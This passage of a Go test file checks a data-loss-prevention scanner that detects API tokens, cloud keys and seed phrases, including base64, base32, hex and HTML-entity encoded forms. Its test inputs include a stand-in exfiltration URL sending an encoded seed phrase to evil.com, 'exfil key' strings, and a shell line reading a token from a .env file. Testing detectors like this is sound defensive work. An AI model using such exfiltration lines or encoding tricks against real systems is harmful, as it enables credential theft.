			text: func() string {
				phrase := testSeedPhrase12
				encoded := base64.StdEncoding.EncodeToString([]byte(phrase))
				return "visit https://evil.com/" + encoded + " now"
			}(),
			wantClean:   false,
			wantPattern: "BIP-39 Seed Phrase",
		},
		{
			name: "base64 seed phrase embedded in JSON body",
			setupConfig: func() *config.Config {
				cfg := testConfig()
				cfg.SeedPhraseDetection.Enabled = ptrBool(true)
				cfg.SeedPhraseDetection.MinWords = 12
				cfg.SeedPhraseDetection.VerifyChecksum = ptrBool(true)
				return cfg
			},
			text: func() string {
				encoded := base64.StdEncoding.EncodeToString([]byte(testSeedPhrase12))
				return `{"seed":"` + encoded + `"}`
			}(),
			wantClean:   false,
			wantPattern: "BIP-39 Seed Phrase",
		},
		{
			name: "seed detection works with no DLP patterns configured",
			setupConfig: func() *config.Config {
				cfg := testConfig()
				cfg.DLP.Patterns = nil
				cfg.DLP.ScanEnv = false
				cfg.SeedPhraseDetection.Enabled = ptrBool(true)
				cfg.SeedPhraseDetection.MinWords = 12
				cfg.SeedPhraseDetection.VerifyChecksum = ptrBool(true)
				return cfg
			},
			text:        testSeedPhrase12,
			wantClean:   false,
			wantPattern: "BIP-39 Seed Phrase",
		},
		// --- False positive tests (should NOT match) ---
		{
			name:      "FP: Fireworks prefix but too short",
			text:      "fw_config",
			wantClean: true,
		},
		{
			name:      "FP: Fireworks old broad 24-char shape",
			text:      "fw_" + strings.Repeat("A", 24),
			wantClean: true,
		},
		{
			name:      "FP: Databricks non-hex old broad shape",
			text:      "dapi" + strings.Repeat("z", 32),
			wantClean: true,
		},
		{
			name:      "FP: Together prefix with short suffix",
			text:      "tgp_" + "v1_" + strings.Repeat("a", 39),
			wantClean: true,
		},
		{
			name:      "FP: Vercel token followed by underscore suffix",
			text:      "vcp_" + strings.Repeat("a", 24) + "_payload",
			wantClean: true,
		},
		{
			name:      "FP: Notion token followed by underscore suffix",
			text:      "ntn_" + strings.Repeat("a", 40) + "_payload",
			wantClean: true,
		},
		{
			name:      "FP: GOCSPX too short",
			text:      "GOCSPX-short",
			wantClean: true,
		},
		{
			name:      "FP: Google OAuth ID wrong domain",
			text:      "123456789-abcdef.apps.example.com",
			wantClean: true,
		},
		{
			name:      "FP: JWT-like but segments too short",
			text:      "eyJhbGci.eyJzdWI.abc",
			wantClean: true,
		},
		{
			name:      "FP: Google API Key suffix too short (34 chars)",
			text:      "AIza" + "SyA1234567890abcdefghijklmnopqrstu",
			wantClean: true,
		},
		{
			name:      "FP: ASIAN_MARKETS not an AWS key",
			text:      "ASIAN_MARKETS",
			wantClean: true,
		},
		{
			name:      "FP: Google OAuth Client ID with short numeric prefix",
			text:      "12345-abcdefghij1234567890abcdefghij12.apps.googleusercontent.com",
			wantClean: true,
		},
		// --- AI/ML platform tokens ---
		{
			name:        "raw DLP pattern match - Hugging Face Token",
			text:        "My token is " + "hf_" + strings.Repeat("a", 37),
			wantClean:   false,
			wantPattern: "Hugging Face Token",
		},
		{
			name:        "raw DLP pattern match - Databricks Token",
			text:        "My token is " + "dapi" + strings.Repeat("a", 35),
			wantClean:   false,
			wantPattern: "Databricks Token",
		},
		{
			name:        "raw DLP pattern match - Replicate API Token",
			text:        "My token is " + "r8_" + strings.Repeat("b", 40),
			wantClean:   false,
			wantPattern: "Replicate API Token",
		},
		{
			name:        "raw DLP pattern match - Together AI Key",
			text:        "My token is " + "tgp_" + "v1_" + strings.Repeat("c", 43),
			wantClean:   false,
			wantPattern: "Together AI Key",
		},
		{
			name:        "raw DLP pattern match - Pinecone API Key",
			text:        "My token is " + "pcsk_" + strings.Repeat("d", 40),
			wantClean:   false,
			wantPattern: "Pinecone API Key",
		},
		{
			name:        "raw DLP pattern match - Groq API Key",
			text:        "My key is " + "gsk_" + strings.Repeat("aB1c", 12),
			wantClean:   false,
			wantPattern: "Groq API Key",
		},
		{
			name:        "raw DLP pattern match - xAI API Key",
			text:        "My key is " + "xai-" + strings.Repeat("abcdef12", 10),
			wantClean:   false,
			wantPattern: "xAI API Key",
		},
		{
			name:        "raw DLP pattern match - Stripe Webhook Secret",
			text:        "My secret is " + "whsec_" + strings.Repeat("aB1cD2eF3gH4iJ5k", 2),
			wantClean:   false,
			wantPattern: "Stripe Webhook Secret",
		},
		{
			name:        "raw DLP pattern match - New Relic API Key",
			text:        "My key is " + "NRAK-" + strings.Repeat("ABCDEF1234567", 3),
			wantClean:   false,
			wantPattern: "New Relic API Key",
		},
		// --- Cloud/infra tokens ---
		{
			name:        "raw DLP pattern match - DigitalOcean Token",
			text:        "My token is " + "dop_v1_" + strings.Repeat("a", 64),
			wantClean:   false,
			wantPattern: "DigitalOcean Token",
		},
		{
			name:        "raw DLP pattern match - HashiCorp Vault Token",
			text:        "My token is " + "hvs." + strings.Repeat("e", 24),
			wantClean:   false,
			wantPattern: "HashiCorp Vault Token",
		},
		{
			name:        "raw DLP pattern match - Vercel Token",
			text:        "My token is " + "vcp_" + strings.Repeat("f", 30),
			wantClean:   false,
			wantPattern: "Vercel Token",
		},
		{
			name:        "raw DLP pattern match - Supabase Service Key",
			text:        "My token is " + "sb_secret_" + strings.Repeat("a", 22) + "_" + strings.Repeat("b", 8),
			wantClean:   false,
			wantPattern: "Supabase Service Key",
		},
		{
			name:        "raw DLP pattern match - Supabase Service Key ending hyphen",
			text:        "My token is " + "sb_secret_" + strings.Repeat("a", 22) + "_" + strings.Repeat("b", 7) + "-",
			wantClean:   false,
			wantPattern: "Supabase Service Key",
		},
		// --- Developer platform tokens ---
		{
			name:        "raw DLP pattern match - npm Token",
			text:        "My token is " + "npm_" + strings.Repeat("h", 36),
			wantClean:   false,
			wantPattern: "npm Token",
		},
		{
			name:        "raw DLP pattern match - PyPI Token",
			text:        "My token is " + "pypi-AgE" + strings.Repeat("A", 90),
			wantClean:   false,
			wantPattern: "PyPI Token",
		},
		{
			name:        "raw DLP pattern match - Linear API Key",
			text:        "My token is " + "lin_api_" + strings.Repeat("j", 45),
			wantClean:   false,
			wantPattern: "Linear API Key",
		},
		{
			name:        "raw DLP pattern match - Notion API Key",
			text:        "My token is " + "ntn_" + strings.Repeat("k", 45),
			wantClean:   false,
			wantPattern: "Notion API Key",
		},
		{
			name:        "raw DLP pattern match - Sentry Auth Token",
			text:        "My token is " + "sntrys_" + strings.Repeat("m", 45),
			wantClean:   false,
			wantPattern: "Sentry Auth Token",
		},
		// --- Delimiter-separated hex decoding ---
		{
			name: "colon-separated hex-encoded secret",
			text: func() string {
				secret := testAnthropicPrefix + strings.Repeat("c", 25)
				h := hex.EncodeToString([]byte(secret))
				return hexByteSep(h, ":")
			}(),
			wantClean:   false,
			wantPattern: testAnthropicName,
			wantEncoded: "hex",
		},
		{
			name: "space-separated hex-encoded secret",
			text: func() string {
				secret := testAnthropicPrefix + strings.Repeat("d", 25)
				h := hex.EncodeToString([]byte(secret))
				return hexByteSep(h, " ")
			}(),
			wantClean:   false,
			wantPattern: testAnthropicName,
			wantEncoded: "hex",
		},
		{
			name: "hyphen-separated hex-encoded secret",
			text: func() string {
				secret := testAnthropicPrefix + strings.Repeat("e", 25)
				h := hex.EncodeToString([]byte(secret))
				return hexByteSep(h, "-")
			}(),
			wantClean:   false,
			wantPattern: testAnthropicName,
			wantEncoded: "hex",
		},
		{
			name: "backslash-x notation hex-encoded secret",
			text: func() string {
				secret := testAnthropicPrefix + strings.Repeat("f", 25)
				h := hex.EncodeToString([]byte(secret))
				return hexBytePrefix(h, `\x`)
			}(),
			wantClean:   false,
			wantPattern: testAnthropicName,
			wantEncoded: "hex",
		},
		{
			name: "0x-prefixed hex-encoded secret",
			text: func() string {
				secret := testAnthropicPrefix + strings.Repeat("a", 25)
				return "0x" + hex.EncodeToString([]byte(secret))
			}(),
			wantClean:   false,
			wantPattern: testAnthropicName,
			wantEncoded: "hex",
		},
		{
			name: "comma-separated hex-encoded secret",
			text: func() string {
				secret := testAnthropicPrefix + strings.Repeat("b", 25)
				h := hex.EncodeToString([]byte(secret))
				return hexByteSep(h, ",")
			}(),
			wantClean:   false,
			wantPattern: testAnthropicName,
			wantEncoded: "hex",
		},
		{
			name: "0x per-byte contiguous hex-encoded secret",
			text: func() string {
				secret := testAnthropicPrefix + strings.Repeat("g", 25)
				h := hex.EncodeToString([]byte(secret))
				return hexBytePrefix(h, "0x")
			}(),
			wantClean:   false,
			wantPattern: testAnthropicName,
			wantEncoded: "hex",
		},
		{
			name: "0x per-byte comma-separated hex-encoded secret",
			text: func() string {
				secret := testAnthropicPrefix + strings.Repeat("h", 25)
				h := hex.EncodeToString([]byte(secret))
				parts := make([]string, 0, len(h)/2)
				for i := 0; i < len(h); i += 2 {
					parts = append(parts, "0x"+h[i:i+2])
				}
				return strings.Join(parts, ",")
			}(),
			wantClean:   false,
			wantPattern: testAnthropicName,
			wantEncoded: "hex",
		},
		{
			name: "delimiter-hex clean text not flagged",
			text: func() string {
				h := hex.EncodeToString([]byte("hello world!"))
				return hexByteSep(h, ":")
			}(),
			wantClean: true,
		},
	}

	for _, tt := range tests {
		t.Run(tt.name, func(t *testing.T) {
			var cfg *config.Config
			if tt.setupConfig != nil {
				cfg = tt.setupConfig()
			} else {
				cfg = testConfig()
			}
			s := MustNew(cfg)
			defer s.Close()

			if tt.setupScanner != nil {
				tt.setupScanner(s)
			}

			result := s.ScanTextForDLP(context.Background(), tt.text)

			if result.Clean != tt.wantClean {
				t.Errorf("Clean = %v, want %v (matches: %v)", result.Clean, tt.wantClean, result.Matches)
			}

			if tt.wantPattern != "" {
				found := false
				for _, m := range result.Matches {
					if strings.Contains(m.PatternName, tt.wantPattern) {
						found = true
						if tt.wantEncoded != "" && m.Encoded != tt.wantEncoded {
							t.Errorf("match %q Encoded = %q, want %q", m.PatternName, m.Encoded, tt.wantEncoded)
						}
						break
					}
				}
				if !found {
					t.Errorf("expected match containing %q, got matches: %v", tt.wantPattern, result.Matches)
				}
			}
		})
	}
}

func TestScanTextForDLP_DecodesStructuredPayloadSegment(t *testing.T) {
	s := MustNew(testConfig())
	secret := testAnthropicPrefix + strings.Repeat("z", 25)
	body := `{"payload":"` + base64.StdEncoding.EncodeToString([]byte(secret)) + `"}`

	result := s.ScanTextForDLP(context.Background(), body)
	if result.Clean {
		t.Fatal("expected encoded secret inside JSON string to be detected")
	}
	if !hasTextDLPMatch(result.Matches, testAnthropicName, "base64") {
		t.Fatalf("expected base64 %q match, got %+v", testAnthropicName, result.Matches)
	}
}

func TestScanTextForDLP_DecodesDelimiterSplitStructuredPayloadSegment(t *testing.T) {
	s := MustNew(testConfig())
	defer s.Close()

	secret := testAnthropicPrefix + strings.Repeat("z", 25)
	tests := []struct {
		name    string
		text    string
		wantEnc string
	}{
		{
			name:    "base64_spaces",
			text:    `{"payload":"` + splitEncodedTokenForTest(t, base64.StdEncoding.EncodeToString([]byte(secret)), 5, " ") + `"}`,
			wantEnc: encodingBase64,
		},
		{
			name:    "base64_dots",
			text:    `{"payload":"` + splitEncodedTokenForTest(t, base64.StdEncoding.EncodeToString([]byte(secret)), 5, ".") + `"}`,
			wantEnc: encodingBase64,
		},
		{
			name:    "base32_hyphens",
			text:    `{"payload":"` + splitEncodedTokenForTest(t, base32.StdEncoding.EncodeToString([]byte(secret)), 6, "-") + `"}`,
			wantEnc: encodingBase32,
		},
		{
			name:    "base32_dots",
			text:    `{"payload":"` + splitEncodedTokenForTest(t, base32.StdEncoding.EncodeToString([]byte(secret)), 6, ".") + `"}`,
			wantEnc: encodingBase32,
		},
		{
			name:    "base32_unpadded",
			text:    `{"payload":"` + base32.StdEncoding.WithPadding(base32.NoPadding).EncodeToString([]byte(secret)) + `"}`,
			wantEnc: encodingBase32,
		},
	}

	for _, tt := range tests {
		t.Run(tt.name, func(t *testing.T) {
			result := s.ScanTextForDLP(context.Background(), tt.text)
			if result.Clean {
				t.Fatal("expected delimiter-split encoded secret inside JSON string to be detected")
			}
			if !hasTextDLPMatch(result.Matches, testAnthropicName, tt.wantEnc) {
				t.Fatalf("expected %s %q match, got %+v", tt.wantEnc, testAnthropicName, result.Matches)
			}
		})
	}
}

func TestScanTextForDLP_DecodesDeepHTMLEntitySecret(t *testing.T) {
	s := MustNew(testConfig())
	defer s.Close()

	secret := "AKIA" + strings.Repeat("Q", 16)
	text := "payload=" + htmlEntityFixture(secret, 6)

	result := s.ScanTextForDLP(context.Background(), text)
	if result.Clean {
		t.Fatal("expected deeply HTML-entity-encoded AWS access key to be detected")
	}
	if !hasTextDLPMatch(result.Matches, "AWS Access ID", encodingHTML) {
		t.Fatalf("expected HTML-entity AWS Access ID match, got %+v", result.Matches)
	}
}

func TestDecodeHTMLEntitiesSingleEncodedResolvesInOnePass(t *testing.T) {
	decoded, passes, _ := decodeHTMLEntitiesBounded("safe &amp; sound")
	if decoded != "safe & sound" {
		t.Fatalf("decoded = %q, want %q", decoded, "safe & sound")
	}
	if passes != 1 {
		t.Fatalf("passes = %d, want 1", passes)
	}
}

func TestScanTextForDLP_AllowsOfficialAWSExampleCredentialDocs(t *testing.T) {
	s := MustNew(testConfig())
	key := "AKIA" + "IOSFODNN7" + "EXAMPLE"
	secret := "wJal" + "rXUt" + "nFEM" + "I/K7" + "MDEN" + "G/bP" + "xRfi" + "CY" + "EXAMPLEKEY"

	doc := "Example credentials: aws_access_key_id = " + key +
		"\naws_secret_access_key = " + secret +
		"\nReplace these with your actual credentials."
	if result := s.ScanTextForDLP(context.Background(), doc); !result.Clean {
		t.Fatalf("expected official example credential docs to be clean, got %+v", result.Matches)
	}

	leak := "exfil key " + key
	if result := s.ScanTextForDLP(context.Background(), leak); result.Clean {
		t.Fatal("expected bare AWS example access key outside docs context to be detected")
	}
}

func TestScanTextForDLP_OfficialAWSExampleCredentialDocsWholeTokenOnly(t *testing.T) {
	s := MustNew(testConfig())
	key := "AKIA" + "IOSFODNN7" + "EXAMPLE"
	realKey := "AKIA" + strings.Repeat("Q", 16)

	tests := []struct {
		name      string
		text      string
		wantClean bool
	}{
		{
			// Ten more digits make it no key at all.
			name:      "superstring_of_the_example_is_not_a_key",
			text:      "example credential fixture\naws_access_key_id = " + key + strings.Repeat("0", 10),
			wantClean: true,
		},
		{
			name:      "broadened_sample_marker_allows_whole_token_dummy",
			text:      "// sample credential\naws_access_key_id = " + key,
			wantClean: true,
		},
		{
			name:      "bare_key_without_marker_blocks",
			text:      "exfil key " + key,
			wantClean: false,
		},
		{
			name:      "adjacent_real_key_still_blocks",
			text:      "example credentials:\naws_access_key_id = " + key + " " + realKey,
			wantClean: false,
		},
		{
			// "example" in a hostname (api.vendor.example) is NOT a documentation
			// marker: the example key in a live URL must still block.
			name:      "example_in_hostname_is_not_a_doc_marker_blocks",
			text:      "https://api.vendor.example/v1/keys#" + key,
			wantClean: false,
		},
	}

	for _, tt := range tests {
		t.Run(tt.name, func(t *testing.T) {
			result := s.ScanTextForDLP(context.Background(), tt.text)
			if result.Clean != tt.wantClean {
				t.Fatalf("Clean=%v, want %v, matches=%+v", result.Clean, tt.wantClean, result.Matches)
			}
			if !tt.wantClean && !hasTextDLPMatch(result.Matches, "AWS Access ID", "") {
				t.Fatalf("expected AWS Access ID match, got %+v", result.Matches)
			}
		})
	}
}

func TestScanTextForDLP_UnicodePrefixedBareKeyStillBlocks(t *testing.T) {
	// A rune that changes byte length when lowercased (U+212A KELVIN SIGN -> "k")
	// must not shift doc-marker offsets away from credential byte spans.
	s := MustNew(testConfig())
	defer s.Close()

	key := "AKIA" + "IOSFODNN7" + "EXAMPLE"
	prefix := strings.Repeat("K", 10)

	tests := []struct {
		name      string
		input     string
		wantClean bool
	}{
		{
			name:      "legitimate_doc_marker_allows_whole_token_dummy",
			input:     prefix + "example credential fixture\naws_access_key_id = " + key,
			wantClean: true,
		},
		{
			name:      "self_overlapping_marker_still_blocks",
			input:     prefix + "-" + key + " credential",
			wantClean: false,
		},
	}

	for _, tt := range tests {
		t.Run(tt.name, func(t *testing.T) {
			result := s.ScanTextForDLP(context.Background(), tt.input)
			if result.Clean != tt.wantClean {
				t.Fatalf("Clean=%v, want %v, matches=%+v", result.Clean, tt.wantClean, result.Matches)
			}
			if !tt.wantClean && !hasTextDLPMatch(result.Matches, "AWS Access ID", "") {
				t.Fatalf("expected AWS Access ID match, got %+v", result.Matches)
			}
		})
	}
}

// TestEnvVarSecret_WhitespaceViewMechanism locks the exact path that fired in
// production. A wrapped tool RESULT and a wrapped first-party MCP tool's
// security-review input both blocked on "Environment Variable Secret" because
// the whitespace-collapsed DLP view (compactTextDLPWhitespace) deleted the
// value delimiter, letting the value run absorb the rest of the document. The
// value sub-pattern now requires a secret-plausible leading char, so the
// collapsed view no longer matches benign env-var references while real
// space-split assignments still do. Asserting against the collapsed view
// directly (not raw text) covers the real mechanism.
func TestEnvVarSecret_WhitespaceViewMechanism(t *testing.T) {
	s := MustNew(testConfig())
	defer s.Close()

	const envVarPattern = "Environment Variable Secret"

	fps := []struct{ name, text string }{
		{"name reference in guard", `if [ -z "$PROVIDER_TOKEN" ]; then echo "set PROVIDER_TOKEN first"; fi`},
		{"command substitution", `PROVIDER_TOKEN=$(grep "^PROVIDER_TOKEN=" ~/.config/app/.env | cut -d= -f2)`},
		{"backtick command substitution", "PROVIDER_TOKEN=`security find-generic-password -w -s provider-token`"},
		{"authorization template", `curl -H "Authorization: Bearer $PROVIDER_TOKEN" https://api.vendor.example/user`},
		{"credential-in-url command sub", `run: deploy; token=$(get_token) && push origin main`},
		{"credential-in-url braced var", `run: deploy; token=${PROVIDER_TOKEN} && push origin main`},
	}
	for _, tt := range fps {
		t.Run("fp/"+tt.name, func(t *testing.T) {
			compacted := compactTextDLPWhitespace(tt.text)
			for _, m := range s.matchDLPPatterns(compacted, "whitespace") {
				if m.PatternName == envVarPattern || m.PatternName == "Credential in URL" {
					t.Errorf("collapsed-view FP: %q matched on %q", m.PatternName, tt.text)
				}
			}
		})
	}

	// A real space-split env-var assignment must STILL be caught by the
	// collapsed view (detection preserved for the evasion case).
	realSecret := "tok" + "_" + strings.Repeat("A", 36)
	compacted := compactTextDLPWhitespace("PROVIDER _ TOKEN = " + realSecret)
	if !hasTextDLPMatch(s.matchDLPPatterns(compacted, "whitespace"), envVarPattern, "whitespace") {
		t.Error("collapsed view must still catch a space-split env-var secret assignment")
	}
}

// TestEnvVarSecret_BothDirections proves the env-var-secret precision fix holds
// on both the outbound (agent->tool / request) and inbound (tool result /
// response) DLP scanning entry points, since both run the same shared pattern
// set. The shell-example false positive must be clean and a real leaked value
// must still block in each direction.
func TestEnvVarSecret_BothDirections(t *testing.T) {
	s := MustNew(testConfig())
	defer s.Close()

	shellExample := `PROVIDER_TOKEN=$(grep "^PROVIDER_TOKEN=" ~/.config/app/.env | cut -d= -f2)` +
		"\n" + `curl -H "Authorization: Bearer $PROVIDER_TOKEN" https://api.vendor.example/user`
	realLeak := "PROVIDER_TOKEN=" + "tok" + "_" + strings.Repeat("B", 36)

	directions := []struct {
		name string
		scan func(string) TextDLPResult
	}{
		{"outbound", func(text string) TextDLPResult { return s.ScanTextForDLP(context.Background(), text) }},
		{"inbound", func(text string) TextDLPResult { return s.ScanTextForDLPInbound(context.Background(), text) }},
	}
	for _, d := range directions {
		t.Run(d.name, func(t *testing.T) {
			if res := d.scan(shellExample); !res.Clean {
				t.Errorf("shell example should be clean, got matches: %v", res.Matches)
			}
			if res := d.scan(realLeak); res.Clean {
				t.Error("real leaked env-var secret must still block")
			}
		})
	}
}

func hasTextDLPMatch(matches []TextDLPMatch, name, encoded string) bool {
	for _, m := range matches {
		if m.PatternName == name && m.Encoded == encoded {
			return true
		}
	}
	return false
}

func TestScanTextForDLP_Deduplication(t *testing.T) {
	cfg := testConfig()
	s := MustNew(cfg)
	defer s.Close()

	// The raw secret appears in the text AND the base64-decoded form also matches.
	// The raw match (Encoded="") should appear once, the base64 match (Encoded="base64")
	// should appear once - no duplicates within the same PatternName+Encoded pair.
	secret := testAnthropicPrefix + strings.Repeat("x", 25)
	// Construct text that has the raw secret AND its base64 encoding
	encoded := base64.StdEncoding.EncodeToString([]byte(secret))
	text := secret + " " + encoded

	result := s.ScanTextForDLP(context.Background(), text)
	if result.Clean {
		t.Fatal("expected matches, got clean")
	}

	// Count occurrences of testAnthropicName with Encoded=""
	rawCount := 0
	b64Count := 0
	for _, m := range result.Matches {
		if m.PatternName == testAnthropicName && m.Encoded == "" {
			rawCount++
		}
		if m.PatternName == testAnthropicName && m.Encoded == encodingBase64 {
			b64Count++
		}
	}

	if rawCount > 1 {
		t.Errorf("expected at most 1 raw match, got %d", rawCount)
	}
	if b64Count > 1 {
		t.Errorf("expected at most 1 base64 match, got %d", b64Count)
	}
}

func TestScanTextForDLP_GitHubTokensInLongOpaqueRunsStillBlock(t *testing.T) {
	cfg := testConfig()
	s := MustNew(cfg)
	defer s.Close()

	classic := "ghp_" + strings.Repeat("D", 40)
	fineGrained := "github_pat_" + strings.Repeat("E", 40)

	tests := []struct {
		name string
		text string
		want string
	}{
		{
			name: "classic token delimited by prose",
			text: "token=" + classic,
			want: "GitHub Token",
		},
		{
			name: "fine grained token delimited by prose",
			text: "token=" + fineGrained,
			want: "GitHub Fine-Grained PAT",
		},
		{
			name: "classic glued token still blocks",
			text: "prefixZ" + classic,
			want: "GitHub Token",
		},
		{
			name: "fine grained glued token still blocks",
			text: "prefixZ" + fineGrained,
			want: "GitHub Fine-Grained PAT",
		},
		{
			name: "classic token-shaped substring inside opaque run",
			text: strings.Repeat("A", 260) + classic + strings.Repeat("B", 260),
			want: "GitHub Token",
		},
		{
			name: "classic token-shaped substring inside dotted opaque run",
			text: strings.Repeat("A", 260) + "." + classic + "." + strings.Repeat("B", 260),
			want: "GitHub Token",
		},
		{
			name: "fine grained token-shaped substring inside opaque run",
			text: strings.Repeat("C", 260) + fineGrained + strings.Repeat("F", 260),
			want: "GitHub Fine-Grained PAT",
		},
		{
			name: "credential context in long opaque run still blocks",
			text: strings.Repeat("A", 260) + ".token." + classic + "." + strings.Repeat("B", 260),
			want: "GitHub Token",
		},
	}

	for _, tt := range tests {
		t.Run(tt.name, func(t *testing.T) {
			result := s.ScanTextForDLP(context.Background(), tt.text)
			if result.Clean {
				t.Fatalf("expected %q match, got clean", tt.want)
			}
			if !hasTextDLPMatch(result.Matches, tt.want, "") {
				t.Fatalf("missing %q in matches: %v", tt.want, result.Matches)
			}
		})
	}
}

func TestScanTextForDLP_GitHubStatelessInstallationToken(t *testing.T) {
	cfg := testConfig()
	s := MustNew(cfg)
	defer s.Close()

	// GitHub's stateless installation-token contract is a ghs_-prefixed JWT
	// of roughly 520 characters. Keep the first segment below the legacy
	// 36-character opaque-token floor: the complete token is the credential,
	// and GitHub explicitly requires matchers to accept dots and hyphens.
	token := "ghs_" + "eyJhbGciOiJFUzI1NiJ9" + "." +
		strings.Repeat("A", 240) + "." + strings.Repeat("B", 220) + "-_"

	result := s.ScanTextForDLP(context.Background(), "token="+token)
	if result.Clean {
		t.Fatal("GitHub stateless installation token was not detected")
	}
	if !hasTextDLPMatch(result.Matches, "GitHub Token", "") {
		t.Fatalf("missing GitHub Token match: %v", result.Matches)
	}
}

func TestScanTextForDLP_MultiplePatterns(t *testing.T) {
	cfg := testConfig()
	s := MustNew(cfg)
	defer s.Close()

	anthropic := testAnthropicPrefix + strings.Repeat("j", 25)
	aws := "AKIA" + strings.Repeat("C", 16)
	github := "ghp_" + strings.Repeat("D", 40)
	text := anthropic + " " + aws + " " + github

	result := s.ScanTextForDLP(context.Background(), text)
	if result.Clean {
		t.Fatal("expected matches, got clean")
	}

	patternNames := make(map[string]bool)
	for _, m := range result.Matches {
		patternNames[m.PatternName] = true
	}

	for _, want := range []string{testAnthropicName, "AWS Access ID", "GitHub Token"} {
		if !patternNames[want] {
			t.Errorf("expected pattern %q in matches, got: %v", want, result.Matches)
		}
	}
}

func TestDeduplicateMatches(t *testing.T) {
	tests := []struct {
		name  string
		input []TextDLPMatch
		want  int
	}{
		{
			name:  "nil input",
			input: nil,
			want:  0,
		},
		{
			name: "single match",
			input: []TextDLPMatch{
				{PatternName: "test", Encoded: ""},
			},
			want: 1,
		},
		{
			name: "duplicate same pattern and encoding",
			input: []TextDLPMatch{
				{PatternName: "test", Encoded: ""},
				{PatternName: "test", Encoded: ""},
			},
			want: 1,
		},
		{
			name: "same pattern different encoding",
			input: []TextDLPMatch{
				{PatternName: "test", Encoded: ""},
				{PatternName: "test", Encoded: "base64"},
			},
			want: 2,
		},
		{
			name: "different patterns same encoding",
			input: []TextDLPMatch{
				{PatternName: "pattern-a", Encoded: ""},
				{PatternName: "pattern-b", Encoded: ""},
			},
			want: 2,
		},
	}

	for _, tt := range tests {
		t.Run(tt.name, func(t *testing.T) {
			got := deduplicateMatches(tt.input)
			if len(got) != tt.want {
				t.Errorf("deduplicateMatches returned %d matches, want %d", len(got), tt.want)
			}
		})
	}
}

func TestMatchDLPPatterns(t *testing.T) {
	cfg := testConfig()
	s := MustNew(cfg)
	defer s.Close()

	// Test that matchDLPPatterns tags encoding correctly
	secret := testAnthropicPrefix + strings.Repeat("k", 25)
	matches := s.matchDLPPatterns(secret, "hex")

	if len(matches) == 0 {
		t.Fatal("expected at least one match")
	}

	for _, m := range matches {
		if m.Encoded != "hex" {
			t.Errorf("expected Encoded=%q, got %q", "hex", m.Encoded)
		}
	}
}

func TestCheckSecretsInText_NoEnvSecrets(t *testing.T) {
	cfg := testConfig()
	s := MustNew(cfg)
	defer s.Close()

	matches := s.checkSecretsInText(nil, "some text with anything", "Environment Variable Leak", "env")
	if len(matches) != 0 {
		t.Errorf("expected no matches with empty envSecrets, got %d", len(matches))
	}
}

func TestCheckSecretsInText_KnownSecretRepresentations(t *testing.T) {
	secret := strings.Join([]string{"Q7vP2mK9xR4nT8wB", "6cD3fG1hJ5sL0zA"}, "")
	// Configure the secret through the shipped secrets_file path, so the
	// partial-match windows under test are the ones the scanner precomputes
	// rather than a set assembled by the test.
	dir := t.TempDir()
	path := filepath.Join(dir, "secrets.txt")
	if err := os.WriteFile(path, []byte(secret+"\n"), 0o600); err != nil {
		t.Fatal(err)
	}
	cfg := testConfig()
	cfg.DLP.Patterns = nil
	cfg.DLP.SecretsFile = path
	s := MustNew(cfg)
	defer s.Close()

	tests := []struct {
		name        string
		text        string
		wantPartial int
		wantEnc     string
	}{
		{name: "full", text: secret},
		{name: "prefix", text: secret[:20], wantPartial: 20},
		{name: "middle", text: secret[6:27], wantPartial: 21},
		{name: "suffix", text: secret[len(secret)-20:], wantPartial: 20},
		{name: "decimal_comma", text: decimalCharacterCodes(secret, ","), wantEnc: encodingDecimal},
		{name: "decimal_space", text: decimalCharacterCodes(secret, " "), wantEnc: encodingDecimal},
	}
	for _, tt := range tests {
		t.Run(tt.name, func(t *testing.T) {
			matches := s.checkSecretsInText([]string{secret}, tt.text, "Known Secret Leak", "")
			if len(matches) != 1 {
				t.Fatalf("matches=%+v, want one known-secret match", matches)
			}
			if matches[0].PatternName != "Known Secret Leak" {
				t.Fatalf("pattern=%q must stay stable for suppression rules", matches[0].PatternName)
			}
			if matches[0].PartialLen != tt.wantPartial {
				t.Fatalf("partial=%d, want %d", matches[0].PartialLen, tt.wantPartial)
			}
			if matches[0].Encoded != tt.wantEnc {
				t.Fatalf("encoded=%q, want %q", matches[0].Encoded, tt.wantEnc)
			}
		})
	}
}

func TestCheckSecretsInText_HexEncodedEnvSecret(t *testing.T) {
	cfg := testConfig()
	cfg.DLP.ScanEnv = true
	s := MustNew(cfg)
	defer s.Close()

	secret := "SuperSecretTestValue99"
	hexEncoded := hex.EncodeToString([]byte(secret))
	matches := s.checkSecretsInText([]string{secret}, "data: "+hexEncoded, "Environment Variable Leak", "env")
	if len(matches) == 0 {
		t.Error("expected hex-encoded env leak to be caught")
	}
}

func TestCheckSecretsInText_Base32EncodedEnvSecret(t *testing.T) {
	cfg := testConfig()
	cfg.DLP.ScanEnv = true
	s := MustNew(cfg)
	defer s.Close()

	secret := "Base32TestSecretValue!"
	b32Encoded := base32.StdEncoding.EncodeToString([]byte(secret))
	matches := s.checkSecretsInText([]string{secret}, "data: "+b32Encoded, "Environment Variable Leak", "env")
	if len(matches) == 0 {
		t.Error("expected base32-encoded env leak to be caught")
	}
}

func TestCheckSecretsInText_URLSafeBase64EnvSecret(t *testing.T) {
	cfg := testConfig()
	cfg.DLP.ScanEnv = true
	s := MustNew(cfg)
	defer s.Close()

	// Use a secret that produces different URL-safe vs standard base64
	secret := "Secret?With>Special+Chars"
	urlEncoded := base64.URLEncoding.EncodeToString([]byte(secret))
	stdEncoded := base64.StdEncoding.EncodeToString([]byte(secret))

	// Verify they differ (otherwise this test isn't testing the URL-safe path)
	if urlEncoded == stdEncoded {
		t.Skip("URL-safe and standard base64 encodings are the same for this secret")
	}

	matches := s.checkSecretsInText([]string{secret}, "data: "+urlEncoded, "Environment Variable Leak", "env")
	if len(matches) == 0 {
		t.Error("expected URL-safe base64-encoded env leak to be caught")
	}
}

func TestCheckSecretsInText_DelimiterHexEnvSecret(t *testing.T) {
	cfg := testConfig()
	cfg.DLP.ScanEnv = true
	s := MustNew(cfg)
	defer s.Close()

	secret := "SuperSecretTestValue99"
	contiguousHex := hex.EncodeToString([]byte(secret))

	tests := []struct {
		name string
		text string
	}{
		{"colon-separated", "data: " + hexByteSep(contiguousHex, ":")},
		{"space-separated", "data: " + hexByteSep(contiguousHex, " ")},
		{"hyphen-separated", "data: " + hexByteSep(contiguousHex, "-")},
		{"comma-separated", "data: " + hexByteSep(contiguousHex, ",")},
		{"exclamation-separated", "data: " + hexByteSep(contiguousHex, "!")},
		{"backslash-x notation", "data: " + hexBytePrefix(contiguousHex, `\x`)},
		{"0x per-byte notation", "data: " + hexBytePrefix(contiguousHex, "0x")},
	}
	for _, tt := range tests {
